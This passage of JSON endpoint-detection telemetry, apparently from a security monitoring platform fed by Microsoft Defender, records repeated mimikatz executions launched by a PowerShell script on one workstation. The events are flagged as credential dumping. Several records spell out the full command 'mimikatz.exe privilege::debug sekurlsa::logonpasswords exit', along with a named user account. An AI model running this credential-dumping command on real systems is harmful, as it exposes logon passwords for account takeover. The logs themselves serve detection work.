(T1003.001)\\\"]\",\"DetectionSource\":\"EDR\",\"Severity\":\"Medium\",\"CloudResource\":null,\"CloudPlatform\":\"\",\"ResourceType\":null,\"ResourceID\":null,\"SubscriptionId\":\"\"},\"Tenant\":\"DefaultTenant\"}",
                        "os": {
                            "metaos": "METAOS_WINDOWS",
                            "os": "OS_WINDOWS"
                        },
                        "parent_commandline": "\"powershell.EXE\" -ExecutionPolicy unrestricted -File C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1",
                        "parent_create_time_usec": "1769776436441251",
                        "parent_image_path": "\\Device\\HarddiskVolume1\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        "parent_name": "powershell.exe",
                        "parent_process_correlation_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478:3648:1769776436441251",
                        "parent_process_id": "3648",
                        "parent_timewindow": "1769776436441251",
                        "parent_windows_sid": "S-1-5-21-46304808-4088984431-2626083411-4998",
                        "process_correlation_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478:5076:1769776437500775",
                        "process_create_time_usec": "1769776437500775",
                        "process_id": "5076",
                        "process_timewindow": "1769776437500775",
                        "program_hash": {
                            "md5": "f4e36ed080e6ea1e4537a4d09bd54b64",
                            "sha1": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                            "sha256": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b"
                        },
                        "resource_id": "event://priv:scwx.process:96072:1769776437500:48a1db8e-53d2-583b-87ee-56177811d6c4",
                        "sensor_cpe": "cpe:2.3:a:microsoft:atp:*:*:*:*:*:*:*:*",
                        "sensor_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                        "sensor_tenant": "00000000-0000-0000-0000-000000000001",
                        "sensor_type": "ENDPOINT_MICROSOFT_ATP",
                        "tenant_id": "96072",
                        "user": {
                            "domain": "SCI",
                            "name": "tom.wall",
                            "original_name": "tom.wall"
                        },
                        "username": "tom.wall",
                        "visibility": "PRIVATE",
                        "windows_sid": "S-1-5-21-46304808-4088984431-2626083411-4998"
                    },
                    "id": "event://priv:scwx.process:96072:1769776437500:48a1db8e-53d2-583b-87ee-56177811d6c4"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:microsoft-atp-normalizer:96072:1769430998895:4f7823a9-2b48-5747-89a5-d5985a7d94e3",
                            "alert://priv:microsoft-atp-normalizer:96072:1769949499362:de7166e5-6b4f-5848-9700-840ffd4487c1",
                            "alert://priv:microsoft-atp-normalizer:96072:1769949647185:07b6aeac-e4ae-54e9-b815-22a439dac9ce",
                            "alert://priv:microsoft-atp-normalizer:96072:1769431283261:522d19c2-d559-5717-903a-099ceee9063b",
                            "alert://priv:event-filter:96072:1769776741055:cc09cb59-9821-556c-8415-93c01ded7db4",
                            "alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8",
                            "alert://priv:event-filter:96072:1769776741055:0f3f9453-e683-5fce-bc97-2ea947701417",
                            "alert://priv:event-filter:96072:1769776741055:5694a1b2-7314-5445-8a26-fef872f34295",
                            "alert://priv:event-filter:96072:1769776741055:90924b2c-2bd2-5ebe-962b-b27bfa4ea930"
                        ],
                        "commandline": "\"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit",
                        "computer": {
                            "domain": "sci.local",
                            "name": "sro-ki04",
                            "original_name": "sro-ki04.sci.local"
                        },
                        "computer_name": "sro-ki04.sci.local",
                        "enrichSummary": "\"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit",
                        "event_time_fidelity": "MICRO",
                        "event_time_usec": "1769949237555385",
                        "host_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                        "host_program": {
                            "access_time_usec": "1727682569786547",
                            "basename": "mimikatz.exe",
                            "create_time_usec": "1769949237538271",
                            "file_hash": {
                                "md5": "f4e36ed080e6ea1e4537a4d09bd54b64",
                                "sha1": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                                "sha256": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b"
                            },
                            "mod_time_us": "1727682569786547",
                            "path": "C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe",
                            "size": "1350048"
                        },
                        "image_path": "C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe",
                        "ingest": {
                            "availability_time_usec": "1769949553192348",
                            "normalizer_source": "INTERNAL",
                            "product": {
                                "category": [
                                    "ENDPOINT"
                                ],
                                "name": "DEFENDER",
                                "vendor": "MICROSOFT"
                            },
                            "transport": "AZURE_EVENT_HUB"
                        },
                        "ingest_time_usec": "1769949553195802",
                        "name": "mimikatz.exe",
                        "normalizer": "microsoft-atp-normalizer",
                        "original_data": "{\"time\":\"2026-02-01T12:38:30.5456492Z\",\"tenantId\":\"00000000-0000-0000-0000-000000000001\",\"operationName\":\"Publish\",\"category\":\"AdvancedHunting-DeviceProcessEvents\",\"_TimeReceivedBySvc\":\"2026-02-01T12:36:04.6750571Z\",\"properties\":{\"InitiatingProcessSHA1\":\"6cbce4a295c163791b60fc23d285e6d84f28ee4c\",\"InitiatingProcessFileSize\":448000,\"InitiatingProcessMD5\":\"7353f60b1739074eb17c5f4dddefe239\",\"InitiatingProcessFileName\":\"powershell.exe\",\"InitiatingProcessParentFileName\":\"svchost.exe\",\"InitiatingProcessFolderPath\":\"c:\\\\windows\\\\system32\\\\windowspowershell\\\\v1.0\\\\powershell.exe\",\"InitiatingProcessCommandLine\":\"\\\"powershell.EXE\\\" -ExecutionPolicy unrestricted -File C:\\\\Users\\\\tom.wall\\\\Documents\\\\mim\\\\mimi.ps1\",\"SHA1\":\"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad\",\"FileSize\":1350048,\"MD5\":\"f4e36ed080e6ea1e4537a4d09bd54b64\",\"FolderPath\":\"C:\\\\Users\\\\tom.wall\\\\Documents\\\\mim\\\\mimi\\\\mimikatz.exe\",\"ProcessCommandLine\":\"\\\"mimikatz.exe\\\" privilege::debug sekurlsa::logonpasswords exit\",\"FileName\":\"mimikatz.exe\",\"ProcessId\":7672,\"InitiatingProcessId\":2420,\"ProcessCreationTime\":\"2026-02-01T12:33:57.5382712Z\",\"DeviceName\":\"sro-ki04.sci.local\",\"DeviceId\":\"75d59114a4a74bff1faf9fb0f66aae97b7ff0478\",\"InitiatingProcessCreationTime\":\"2026-02-01T12:33:56.5549376Z\",\"InitiatingProcessAccountName\":\"tom.wall\",\"InitiatingProcessAccountDomain\":\"sci\",\"InitiatingProcessAccountSid\":\"S-1-5-21-46304808-4088984431-2626083411-4998\",\"InitiatingProcessSignatureStatus\":\"Valid\",\"InitiatingProcessSignerType\":\"OsVendor\",\"InitiatingProcessParentId\":1948,\"ReportId\":131228,\"InitiatingProcessParentCreationTime\":\"2026-01-16T14:34:22.4883967Z\",\"InitiatingProcessTokenElevation\":\"TokenElevationTypeDefault\",\"InitiatingProcessIntegrityLevel\":\"High\",\"AccountDomain\":\"sci\",\"AccountName\":\"tom.wall\",\"ProcessTokenElevation\":\"TokenElevationTypeDefault\",\"ProcessIntegrityLevel\":\"High\",\"AccountSid\":\"S-1-5-21-46304808-4088984431-2626083411-4998\",\"AppGuardContainerId\":\"\",\"SHA256\":\"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b\",\"InitiatingProcessSHA256\":\"de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c\",\"InitiatingProcessLogonId\":0,\"LogonId\":371423318,\"InitiatingProcessAccountUpn\":\"user4@example.com\",\"InitiatingProcessAccountObjectId\":\"00000000-0000-0000-0000-000000000002\",\"AccountUpn\":\"user4@example.com\",\"AccountObjectId\":\"00000000-0000-0000-0000-000000000002\",\"AdditionalFields\":null,\"InitiatingProcessVersionInfoCompanyName\":\"Microsoft Corporation\",\"InitiatingProcessVersionInfoProductName\":\"Microsoft® Windows® Operating System\",\"InitiatingProcessVersionInfoProductVersion\":\"10.0.17763.1\",\"InitiatingProcessVersionInfoInternalFileName\":\"POWERSHELL\",\"InitiatingProcessVersionInfoOriginalFileName\":\"PowerShell.EXE\",\"InitiatingProcessVersionInfoFileDescription\":\"Windows PowerShell\",\"ProcessVersionInfoCompanyName\":\"gentilkiwi (Benjamin DELPY)\",\"ProcessVersionInfoProductName\":\"mimikatz\",\"ProcessVersionInfoProductVersion\":\"203.0.113.1\",\"ProcessVersionInfoInternalFileName\":\"mimikatz\",\"ProcessVersionInfoOriginalFileName\":\"mimikatz.exe\",\"ProcessVersionInfoFileDescription\":\"mimikatz for Windows\",\"InitiatingProcessSessionId\":0,\"CreatedProcessSessionId\":0,\"IsInitiatingProcessRemoteSession\":false,\"InitiatingProcessRemoteSessionDeviceName\":null,\"InitiatingProcessRemoteSessionIP\":null,\"IsProcessRemoteSession\":false,\"ProcessRemoteSessionDeviceName\":null,\"ProcessRemoteSessionIP\":null,\"ProcessUniqueId\":\"185492009652359937\",\"InitiatingProcessUniqueId\":\"185492009652359935\",\"ActionType\":\"ProcessCreated\",\"Timestamp\":\"2026-02-01T12:33:57.5553854Z\",\"MachineGroup\":\"UnassignedGroup\"},\"Tenant\":\"DefaultTenant\"}",
                        "os": {
                            "metaos": "METAOS_WINDOWS",
                            "os": "OS_WINDOWS"
                        },
                        "parent_commandline": "\"powershell.EXE\" -ExecutionPolicy unrestricted -File C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1",
                        "parent_create_time_usec": "1769949236554937",
                        "parent_image_path": "c:\\windows\\system32\\windowspowershell\\v1.0\\powershell.exe",
                        "parent_name": "powershell.exe",
                        "parent_process_correlation_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478:2420:1769949236554937",
                        "parent_process_id": "2420",
                        "parent_timewindow": "1769949236554937",
                        "parent_windows_sid": "S-1-5-21-46304808-4088984431-2626083411-4998",
                        "process_correlation_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478:7672:1769949237538271",
                        "process_create_time_usec": "1769949237538271",
                        "process_id": "7672",
                        "process_timewindow": "1769949237538271",
                        "program_hash": {
                            "md5": "f4e36ed080e6ea1e4537a4d09bd54b64",
                            "sha1": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                            "sha256": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b"
                        },
                        "resource_id": "event://priv:scwx.process:96072:1769949237538:6b4475fc-2c55-5f68-9aa3-fd2fee38b5f2",
                        "sensor_cpe": "cpe:2.3:a:microsoft:atp:*:*:*:*:*:*:*:*",
                        "sensor_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                        "sensor_tenant": "00000000-0000-0000-0000-000000000001",
                        "sensor_type": "ENDPOINT_MICROSOFT_ATP",
                        "tenant_id": "96072",
                        "user": {
                            "domain": "sci",
                            "name": "tom.wall",
                            "original_name": "sci\\tom.wall"
                        },
                        "username": "sci\\tom.wall",
                        "visibility": "PRIVATE",
                        "windows_sid": "S-1-5-21-46304808-4088984431-2626083411-4998"
                    },
                    "id": "event://priv:scwx.process:96072:1769949237538:6b4475fc-2c55-5f68-9aa3-fd2fee38b5f2"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:microsoft-atp-normalizer:96072:1770122215923:82d7e8c3-444f-5255-a99a-c673605c4a9e",
                            "alert://priv:microsoft-atp-normalizer:96072:1770122325414:bcd033b8-edff-5760-ab27-39440c165a8c",
                            "alert://priv:microsoft-atp-normalizer:96072:1770122216348:77cd8d3c-6549-571f-b411-c353b8299341",
                            "alert://priv:event-filter:96072:1769776741055:5694a1b2-7314-5445-8a26-fef872f34295",
                            "alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8",
                            "alert://priv:event-filter:96072:1769776741055:90924b2c-2bd2-5ebe-962b-b27bfa4ea930",
                            "alert://priv:event-filter:96072:1769776741055:0f3f9453-e683-5fce-bc97-2ea947701417",
                            "alert://priv:event-filter:96072:1769776741055:cc09cb59-9821-556c-8415-93c01ded7db4",
                            "alert://priv:microsoft-atp-normalizer:96072:1770122364906:f1abe4b0-cc9f-588c-b918-665be6e22b93",
                            "alert://priv:microsoft-atp-normalizer:96072:1770122450682:44899334-f866-5772-8fd7-49a22bb258ce",
                            "alert://priv:microsoft-atp-normalizer:96072:1770122493392:af7f112a-38e9-5416-911c-33b8e68684c4",
                            "alert://priv:microsoft-atp-normalizer:96072:1769777435054:c1de493a-7736-5a24-bbae-f912110bc1fa",
                            "alert://priv:microsoft-atp-normalizer:96072:1769604149937:393e20ce-aa28-5dc7-b4c0-97b66920ca8e",
                            "alert://priv:microsoft-atp-normalizer:96072:1769604121692:5ddca31a-ea29-5061-bc66-6a3902f60414"
                        ],
                        "commandline": "\"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit",
                        "computer": {
                            "domain": "sci.local",
                            "name": "sro-ki04",
                            "original_name": "sro-ki04"
                        },
                        "computer_name": "sro-ki04",
                        "enrichSummary": "\"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit",
                        "event_time_fidelity": "MICRO",
                        "event_time_usec": "1770122037743120",
                        "host_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                        "host_program": {
                            "access_time_usec": "1727682569786547",
                            "basename": "mimikatz.exe",
                            "create_time_usec": "1727682569786547",
                            "file_hash": {
                                "md5": "f4e36ed080e6ea1e4537a4d09bd54b64",
                                "sha1": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                                "sha256": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b"
                            },
                            "mod_time_us": "1727682569786547",
                            "path": "C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe",
                            "size": "1350048"
                        },
                        "image_path": "C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe",
                        "ingest": {
                            "availability_time_usec": "1770122354280441",
                            "normalizer_source": "INTERNAL",
                            "product": {
                                "category": [
                                    "ENDPOINT"
                                ],
                                "name": "DEFENDER",
                                "vendor": "MICROSOFT"
                            },
                            "transport": "AZURE_EVENT_HUB"
                        },
                        "ingest_time_usec": "1770124133654457",
                        "name": "mimikatz.exe",
                        "normalizer": "microsoft-atp-normalizer",
                        "original_data": "{\"time\":\"2026-02-03T13:07:19.1845368Z\",\"tenantId\":\"00000000-0000-0000-0000-000000000001\",\"operationName\":\"Publish\",\"category\":\"AdvancedHunting-AlertEvidence\",\"_TimeReceivedBySvc\":\"2026-02-03T13:07:04.1470000Z\",\"properties\":{\"Timestamp\":\"2026-02-03T12:33:58.699663Z\",\"AlertId\":\"da9fba0c06-289a-492a-bc40-bc9d5913e812_1\",\"EntityType\":\"Process\",\"EvidenceRole\":\"Related\",\"SHA1\":\"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad\",\"SHA256\":\"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b\",\"RemoteIP\":null,\"LocalIP\":null,\"RemoteUrl\":null,\"AccountName\":null,\"AccountDomain\":null,\"AccountSid\":null,\"AccountObjectId\":null,\"DeviceId\":null,\"ThreatFamily\":\"Mimikatz\",\"EvidenceDirection\":null,\"AdditionalFields\":\"{\\\"ProcessId\\\":\\\"9740\\\",\\\"CommandLine\\\":\\\"\\\\\\\"mimikatz.exe\\\\\\\" privilege::debug sekurlsa::logonpasswords exit\\\",\\\"ElevationToken\\\":\\\"Default\\\",\\\"CreationTimeUtc\\\":\\\"2026-02-03T12:33:57.7431208Z\\\",\\\"ImageFile\\\":{\\\"$id\\\":\\\"2\\\",\\\"Directory\\\":\\\"C:\\\\\\\\Users\\\\\\\\tom.wall\\\\\\\\Documents\\\\\\\\mim\\\\\\\\mimi\\\",\\\"Name\\\":\\\"mimikatz.exe\\\",\\\"Host\\\":{\\\"$id\\\":\\\"3\\\",\\\"DnsDomain\\\":\\\"sci.local\\\",\\\"HostName\\\":\\\"sro-ki04\\\",\\\"NetBiosName\\\":\\\"sro-ki04.sci.local\\\",\\\"OSFamily\\\":\\\"Windows\\\",\\\"OSVersion\\\":\\\"10.0\\\",\\\"IsDomainJoined\\\":true,\\\"RemediationProviders\\\":[{\\\"RemediationState\\\":\\\"Active\\\",\\\"RemediationDate\\\":\\\"2026-02-03T13:07:02.0986509Z\\\",\\\"Type\\\":\\\"remediation-provider\\\"}],\\\"LastRemediationState\\\":\\\"Active\\\",\\\"ThreatAnalysisSummary\\\":[{\\\"AnalyzersResult\\\":[],\\\"Verdict\\\":\\\"Suspicious\\\",\\\"AnalysisDate\\\":\\\"2026-02-03T13:07:02.0986509Z\\\"}],\\\"LastVerdict\\\":\\\"Suspicious\\\",\\\"Asset\\\":true,\\\"DetailedRoles\\\":[\\\"PrimaryDevice\\\"],\\\"RbacScopes\\\":{\\\"ScopesPerType\\\":{\\\"MachineGroupIds\\\":{\\\"Mode\\\":\\\"Any\\\",\\\"Scopes\\\":[\\\"324\\\"]},\\\"Workloads\\\":{\\\"Mode\\\":\\\"All\\\",\\\"Scopes\\\":[\\\"Mdatp\\\"]}}},\\\"Type\\\":\\\"host\\\",\\\"LeadingHost\\\":true,\\\"Role\\\":0,\\\"MachineId\\\":\\\"75d59114a4a74bff1faf9fb0f66aae97b7ff0478\\\",\\\"MachineIdType\\\":3,\\\"HostMachineId\\\":null,\\\"DetectionStatus\\\":\\\"Detected\\\",\\\"SuspicionLevel\\\":\\\"Suspicious\\\",\\\"IsIoc\\\":false,\\\"MergeByKey\\\":\\\"xp8MwzuFesfpmQ1HPVhlEk9tgH8=\\\",\\\"MergeByKeyHex\\\":\\\"C69F0CC33B857AC7E9990D473D5865124F6D807F\\\"},\\\"FileHashes\\\":[{\\\"$id\\\":\\\"4\\\",\\\"Algorithm\\\":\\\"SHA1\\\",\\\"Value\\\":\\\"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"5\\\",\\\"Algorithm\\\":\\\"SHA1\\\",\\\"Value\\\":\\\"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"6\\\",\\\"Algorithm\\\":\\\"MD5\\\",\\\"Value\\\":\\\"f4e36ed080e6ea1e4537a4d09bd54b64\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"7\\\",\\\"Algorithm\\\":\\\"SHA256\\\",\\\"Value\\\":\\\"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b\\\",\\\"Type\\\":\\\"filehash\\\"}],\\\"RemediationProviders\\\":[{\\\"RemediationState\\\":\\\"Active\\\",\\\"RemediationDate\\\":\\\"2026-02-03T12:33:58.699663Z\\\",\\\"Type\\\":\\\"remediation-provider\\\"}],\\\"LastRemediationState\\\":\\\"Active\\\",\\\"ThreatAnalysisSummary\\\":[{\\\"AnalyzersResult\\\":[],\\\"Verdict\\\":\\\"Malicious\\\",\\\"AnalysisDate\\\":\\\"2026-02-03T12:33:58.699663Z\\\"}],\\\"LastVerdict\\\":\\\"Malicious\\\",\\\"RbacScopes\\\":{\\\"ScopesPerType\\\":{\\\"MachineGroupIds\\\":{\\\"Mode\\\":\\\"Any\\\",\\\"Scopes\\\":[\\\"324\\\"]},\\\"Workloads\\\":{\\\"Mode\\\":\\\"All\\\",\\\"Scopes\\\":[\\\"Mdatp\\\"]}}},\\\"Type\\\":\\\"file\\\",\\\"LsHash\\\":\\\"efdff97f5f5d55f6bfdea657db9ad957eeda67fd69a975ed6e6ebbfefda7575d957f9a66b9fa9aa6b569aaaae97eee95695d6fb67effeff6765f5bd5a6dbaba7\\\",\\\"ReferenceId\\\":\\\"07ec6e08-f001-4780-9358-74a61bd5c721:a7cdb3e73726\\\",\\\"DetectionStatus\\\":\\\"Detected\\\",\\\"ThreatFamilyName\\\":\\\"Mimikatz\\\",\\\"SuspicionLevel\\\":\\\"Suspicious\\\",\\\"IsIoc\\\":true,\\\"IsPe\\\":true,\\\"LastAccessTimeUtc\\\":\\\"2024-09-30T07:49:29.7865476Z\\\",\\\"LastWriteTimeUtc\\\":\\\"2024-09-30T07:49:29.7865476Z\\\",\\\"Publisher\\\":\\\"gentilkiwi (Benjamin DELPY)\\\",\\\"KnownPrevalence\\\":2,\\\"FirstSeen\\\":\\\"2024-10-12T08:34:55.5252361\\\",\\\"Role\\\":1,\\\"MergeByKey\\\":\\\"ZFdA10frfHGqI1KJN9e9pgQE2SU=\\\",\\\"MergeByKeyHex\\\":\\\"645740D747EB7C71AA23528937D7BDA60404D925\\\"},\\\"Account\\\":{\\\"$id\\\":\\\"8\\\",\\\"InventoryIdentityId\\\":\\\"User_00000000-0000-0000-0000-000000000001_00000000-0000-0000-0000-000000000003\\\",\\\"Name\\\":\\\"tom.wall\\\",\\\"NTDomain\\\":\\\"SCI\\\",\\\"UPNSuffix\\\":\\\"smithscogwheels.com\\\",\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"Sid\\\":\\\"S-1-5-21-46304808-4088984431-2626083411-4998\\\",\\\"AadUserId\\\":\\\"00000000-0000-0000-0000-000000000002\\\",\\\"IsDomainJoined\\\":true,\\\"DisplayName\\\":\\\"Tom Wall\\\",\\\"RemediationProviders\\\":[{\\\"RemediationState\\\":\\\"Active\\\",\\\"RemediationDate\\\":\\\"2026-02-03T13:07:02.0986509Z\\\",\\\"Type\\\":\\\"remediation-provider\\\"}],\\\"LastRemediationState\\\":\\\"Active\\\",\\\"ThreatAnalysisSummary\\\":[{\\\"AnalyzersResult\\\":[],\\\"Verdict\\\":\\\"Suspicious\\\",\\\"AnalysisDate\\\":\\\"2026-02-03T13:07:02.0986509Z\\\"}],\\\"LastVerdict\\\":\\\"Suspicious\\\",\\\"Asset\\\":true,\\\"RbacScopes\\\":{\\\"ScopesPerType\\\":{\\\"MachineGroupIds\\\":{\\\"Mode\\\":\\\"Any\\\",\\\"Scopes\\\":[\\\"324\\\"]},\\\"Workloads\\\":{\\\"Mode\\\":\\\"All\\\",\\\"Scopes\\\":[\\\"Mdatp\\\"]}}},\\\"Type\\\":\\\"account\\\",\\\"UserPrincipalName\\\":\\\"user4@example.com\\\",\\\"Role\\\":0,\\\"ReferenceId\\\":\\\"9dd96084-f34a-4a6d-a4c6-4530db812315:3999b7886f35\\\",\\\"DetectionStatus\\\":\\\"Detected\\\",\\\"SuspicionLevel\\\":\\\"Suspicious\\\",\\\"IsIoc\\\":true,\\\"MergeByKey\\\":\\\"8QrcYFpmqKqUo7xC/CbNsN3O0Sc=\\\",\\\"MergeByKeyHex\\\":\\\"F10ADC605A66A8AA94A3BC42FC26CDB0DDCED127\\\"},\\\"ParentProcess\\\":{\\\"$id\\\":\\\"9\\\",\\\"ProcessId\\\":\\\"1092\\\",\\\"CommandLine\\\":\\\"\\\\\\\"powershell.EXE\\\\\\\" -ExecutionPolicy unrestricted -File C:\\\\\\\\Users\\\\\\\\tom.wall\\\\\\\\Documents\\\\\\\\mim\\\\\\\\mimi.ps1\\\",\\\"CreationTimeUtc\\\":\\\"2026-02-03T12:33:56.5715267Z\\\",\\\"ImageFile\\\":{\\\"$id\\\":\\\"10\\\",\\\"Directory\\\":\\\"C:\\\\\\\\Windows\\\\\\\\System32\\\\\\\\WindowsPowerShell\\\\\\\\v1.0\\\",\\\"Name\\\":\\\"powershell.exe\\\",\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"SizeInBytes\\\":448000,\\\"FileHashes\\\":[{\\\"$id\\\":\\\"11\\\",\\\"Algorithm\\\":\\\"SHA1\\\",\\\"Value\\\":\\\"6cbce4a295c163791b60fc23d285e6d84f28ee4c\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"12\\\",\\\"Algorithm\\\":\\\"MD5\\\",\\\"Value\\\":\\\"7353f60b1739074eb17c5f4dddefe239\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"13\\\",\\\"Algorithm\\\":\\\"SHA256\\\",\\\"Value\\\":\\\"de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c\\\",\\\"Type\\\":\\\"filehash\\\"}],\\\"CreatedTimeUtc\\\":\\\"2018-09-15T07:14:14.4547673Z\\\",\\\"Type\\\":\\\"file\\\",\\\"LsHash\\\":\\\"efebfeafdbd65a5eaba9a55f979aa95f9e6576b95fb5b5deff7bf66f9f56a65ee57f9fd5aafa5fa5a57f9e96fa6fffa9699f5fa5a5eeaff7b55e5fda659f5f66\\\",\\\"IsPe\\\":true,\\\"LastAccessTimeUtc\\\":\\\"2018-09-15T07:14:14.4547673Z\\\",\\\"LastWriteTimeUtc\\\":\\\"2018-09-15T07:14:14.4547673Z\\\",\\\"Publisher\\\":\\\"Microsoft Corporation\\\",\\\"KnownPrevalence\\\":979675,\\\"FirstSeen\\\":\\\"2024-08-14T11:59:31.8693523\\\"},\\\"Account\\\":{\\\"$ref\\\":\\\"8\\\"},\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"CreatedTimeUtc\\\":\\\"2026-02-03T12:33:56.5715267Z\\\",\\\"Type\\\":\\\"process\\\"},\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"CreatedTimeUtc\\\":\\\"2026-02-03T12:33:57.7431208Z\\\",\\\"RemediationProviders\\\":[{\\\"RemediationState\\\":\\\"Active\\\",\\\"RemediationDate\\\":\\\"2026-02-03T13:07:02.0986509Z\\\",\\\"Type\\\":\\\"remediation-provider\\\"}],\\\"LastRemediationState\\\":\\\"Active\\\",\\\"ThreatAnalysisSummary\\\":[{\\\"AnalyzersResult\\\":[],\\\"Verdict\\\":\\\"Suspicious\\\",\\\"AnalysisDate\\\":\\\"2026-02-03T13:07:02.0986509Z\\\"}],\\\"LastVerdict\\\":\\\"Suspicious\\\",\\\"RbacScopes\\\":{\\\"ScopesPerType\\\":{\\\"MachineGroupIds\\\":{\\\"Mode\\\":\\\"Any\\\",\\\"Scopes\\\":[\\\"324\\\"]},\\\"Workloads\\\":{\\\"Mode\\\":\\\"All\\\",\\\"Scopes\\\":[\\\"Mdatp\\\"]}}},\\\"Type\\\":\\\"process\\\",\\\"ReferenceId\\\":\\\"9dd96084-f34a-4a6d-a4c6-4530db812315:f6e84eb74a78\\\",\\\"DetectionStatus\\\":\\\"Detected\\\",\\\"SuspicionLevel\\\":\\\"Suspicious\\\",\\\"IsIoc\\\":true,\\\"Role\\\":1,\\\"MergeByKey\\\":\\\"yeJZksVmVd34SAIgoBBAFLKoNgw=\\\",\\\"MergeByKeyHex\\\":\\\"C9E25992C56655DDF8480220A0104014B2A8360C\\\"}\",\"MachineGroup\":null,\"NetworkMessageId\":null,\"ServiceSource\":\"Microsoft Defender for Endpoint\",\"FileName\":\"mimikatz.exe\",\"FolderPath\":\"C:\\\\Users\\\\tom.wall\\\\Documents\\\\mim\\\\mimi\",\"ProcessCommandLine\":\"\\\"mimikatz.exe\\\" privilege::debug sekurlsa::logonpasswords exit\",\"EmailSubject\":null,\"ApplicationId\":null,\"Application\":null,\"DeviceName\":null,\"FileSize\":null,\"RegistryKey\":null,\"RegistryValueName\":null,\"RegistryValueData\":null,\"AccountUpn\":null,\"OAuthApplicationId\":null,\"Categories\":\"[\\\"SuspiciousActivity\\\"]\",\"Title\":\"Potential human-operated malicious activity\",\"AttackTechniques\":\"[\\\"OS Credential Dumping (T1003)\\\",\\\"Pass the Ticket (T1550.003)\\\"]\",\"DetectionSource\":\"EDR\",\"Severity\":\"High\",\"CloudResource\":null,\"CloudPlatform\":\"\",\"ResourceType\":null,\"ResourceID\":null,\"SubscriptionId\":\"\"},\"Tenant\":\"DefaultTenant\"}",
                        "os": {
                            "metaos": "METAOS_WINDOWS",
                            "os": "OS_WINDOWS"
                        },
                        "parent_commandline": "\"powershell.EXE\" -ExecutionPolicy unrestricted -File C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1",
                        "parent_create_time_usec": "1770122036571526",
                        "parent_image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        "parent_name": "powershell.exe",
                        "parent_process_correlation_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478:1092:1770122036571526",
                        "parent_process_id": "1092",
                        "parent_timewindow": "1770122036571526",
                        "parent_windows_sid": "S-1-5-21-46304808-4088984431-2626083411-4998",
                        "process_correlation_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478:9740:1770122037743120",
                        "process_create_time_usec": "1770122037743120",
                        "process_id": "9740",
                        "process_timewindow": "1770122037743120",
                        "program_hash": {
                            "md5": "f4e36ed080e6ea1e4537a4d09bd54b64",
                            "sha1": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                            "sha256": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b"
                        },
                        "resource_id": "event://priv:scwx.process:96072:1770122037743:6d216924-4cb0-5810-9570-8b48b81aa314",
                        "sensor_cpe": "cpe:2.3:a:microsoft:atp:*:*:*:*:*:*:*:*",
                        "sensor_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                        "sensor_tenant": "00000000-0000-0000-0000-000000000001",
                        "sensor_type": "ENDPOINT_MICROSOFT_ATP",
                        "tenant_id": "96072",
                        "user": {
                            "domain": "SCI",
                            "name": "tom.wall",
                            "original_name": "tom.wall"
                        },
                        "username": "tom.wall",
                        "visibility": "PRIVATE",
                        "windows_sid": "S-1-5-21-46304808-4088984431-2626083411-4998"
                    },
